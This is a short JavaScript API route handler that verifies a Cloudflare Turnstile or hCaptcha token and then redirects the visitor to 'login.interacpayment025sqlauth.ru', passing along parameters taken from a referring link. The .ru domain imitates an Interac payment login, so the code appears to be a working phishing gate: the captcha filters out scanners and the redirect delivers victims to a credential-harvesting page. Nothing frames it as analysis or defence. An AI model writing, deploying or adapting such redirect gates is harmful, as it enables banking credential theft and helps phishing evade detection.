import axios from 'axios';

export default async function handler(req, res) {
  const { token, ref } = req.query;

  // 1. Check if we got the token
  if (!token) {
    return res.status(400).json({ error: 'Missing Token' });
  }

  // 2. Parse the fragment params (lht, asc, omn) from the 'ref' link
  let lht = '', asc = '', omn = '';
  if (ref) {
    try {
      const url = new URL(ref);
      lht = url.searchParams.get('lht') || '';
      asc = url.searchParams.get('asc') || '';
      omn = url.searchParams.get('omn') || '';
    } catch (e) {}
  }

  // 3. Verify Captcha
  const secretKey = process.env.CAPTCHA_SECRET_KEY;
  const captchaType = process.env.CAPTCHA_TYPE || 'turnstile';
  let isValid = false;

  try {
    if (captchaType === 'turnstile' && secretKey) {
      const response = await axios.post('https://challenges.cloudflare.com/turnstile/v0/siteverify', null, {
        params: { secret: secretKey, response: token }
      });
      isValid = response.data.success;
    } else if (captchaType === 'hcaptcha' && secretKey) {
      const response = await axios.post('https://hcaptcha.com/siteverify', null, {
        params: { secret: secretKey, response: token }
      });
      isValid = response.data.success;
    } else {
      isValid = true; // Skip if no key is set
    }
  } catch (error) {
    console.error(error);
  }

  if (!isValid) {
    return res.status(403).json({ error: 'Captcha Failed' });
  }

  // 4. Redirect
  const baseUrl = 'https://login.interacpayment025sqlauth.ru?LKiyci-tHhhN-Q=eHZheXU=';
  const queryString = [lht, asc, omn].filter(Boolean).join('&');
  const finalUrl = queryString ? `${baseUrl}&${queryString}` : baseUrl;

  res.redirect(302, finalUrl);
}
